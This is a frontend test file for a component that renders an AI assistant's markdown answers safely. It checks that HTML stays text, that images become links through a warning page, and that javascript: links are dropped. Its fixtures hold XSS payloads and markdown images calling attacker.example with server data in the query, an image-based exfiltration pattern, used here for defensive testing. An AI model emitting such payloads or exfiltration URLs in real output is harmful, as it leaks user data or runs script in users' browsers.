import { render, screen } from '@testing-library/react'
import { expect, it } from 'vitest'
import { AssistantText } from './AssistantText'

it('shows HTML the model wrote as text and never runs it', () => {
  // WEB-01, SEC-06
  const text = 'Add **this** to <Directory /var/www>\n\n<script>alert(1)</script> <img src=x onerror="alert(1)">'
  const { container } = render(<AssistantText text={text} />)
  expect(container.querySelector('script, img')).toBeNull()
  expect(screen.getByText('this').tagName).toBe('STRONG')
  expect(container.textContent).toContain('<Directory /var/www>')
  expect(container.textContent).toContain('<script>alert(1)</script>')
})

/** Where a link in an answer leads: the address the warning page will offer. */
function leadsTo(link: HTMLElement) {
  const href = link.getAttribute('href') ?? ''
  expect(href.startsWith('#/redirect-warning?')).toBe(true)
  expect(link).toHaveAttribute('target', '_blank')
  expect(link.getAttribute('rel')).toContain('noopener')
  return new URLSearchParams(href.slice(href.indexOf('?'))).get('q')
}

it('never loads images: each becomes a link through the warning page', () => {
  // #133: loading an image sends a request to an address the model wrote.
  const text = [
    'Inline ![chart](https://attacker.example/c.png?d=web1&x=1) and [![badge](https://attacker.example/b.svg)](https://example.com)',
    '',
    'By reference ![logo][1]',
    '',
    '[1]: https://attacker.example/r.png?d=web1',
  ].join('\n')
  const { container } = render(<AssistantText text={text} />)
  expect(container.querySelector('img')).toBeNull()
  expect(leadsTo(screen.getByRole('link', { name: '이미지: chart' }))).toBe('https://attacker.example/c.png?d=web1&x=1')
  expect(leadsTo(screen.getByRole('link', { name: '이미지: logo' }))).toBe('https://attacker.example/r.png?d=web1')
  // A link cannot hold a link, so the image inside one becomes its words.
  expect(leadsTo(screen.getByRole('link', { name: '이미지: badge' }))).toBe('https://example.com')
  expect(container.querySelectorAll('a a')).toHaveLength(0)
})

it('opens links through the warning page, and keeps links within the answer', () => {
  const text = 'See [the guide](https://example.com/guide?a=1#top), www.example.org and a note.[^1]\n\n[^1]: The note.'
  const { container } = render(<AssistantText text={text} />)
  expect(leadsTo(screen.getByRole('link', { name: 'the guide' }))).toBe('https://example.com/guide?a=1#top')
  expect(leadsTo(screen.getByRole('link', { name: 'www.example.org' }))).toBe('http://www.example.org')
  const note = container.querySelector('a[data-footnote-ref]')
  expect(note?.getAttribute('href')).toMatch(/^#/)
  expect(note).not.toHaveAttribute('target')
})

it('drops links to scripts', () => {
  render(<AssistantText text="[open](javascript:alert(1))" />)
  expect(screen.getByText('open').getAttribute('href') ?? '').not.toContain('javascript')
})

it('shows tables, and HTML inside them stays text', () => {
  const { container } = render(<AssistantText text={'| 서버 | 판정 |\n|---|---|\n| web1 | <b>취약</b> |'} />)
  expect(screen.getByRole('table')).toHaveTextContent('web1')
  expect(container.querySelector('b')).toBeNull()
  expect(screen.getByRole('table')).toHaveTextContent('<b>취약</b>')
})

it('shows an answer split into blocks as one, code and lists kept whole', () => {
  const text = [
    'First paragraph.',
    '',
    '```sh',
    'grep telnet /etc/services',
    '',
    'echo done',
    '```',
    '',
    '1. Collect',
    '',
    '   again later',
    '2. Judge',
  ].join('\n')
  const { container } = render(<AssistantText text={text} />)
  expect(container.querySelectorAll('pre')).toHaveLength(1)
  expect(container.querySelector('pre')).toHaveTextContent('grep telnet /etc/services echo done')
  expect(container.querySelectorAll('ol')).toHaveLength(1)
  expect(container.querySelector('ol')).toHaveTextContent('again later')
})
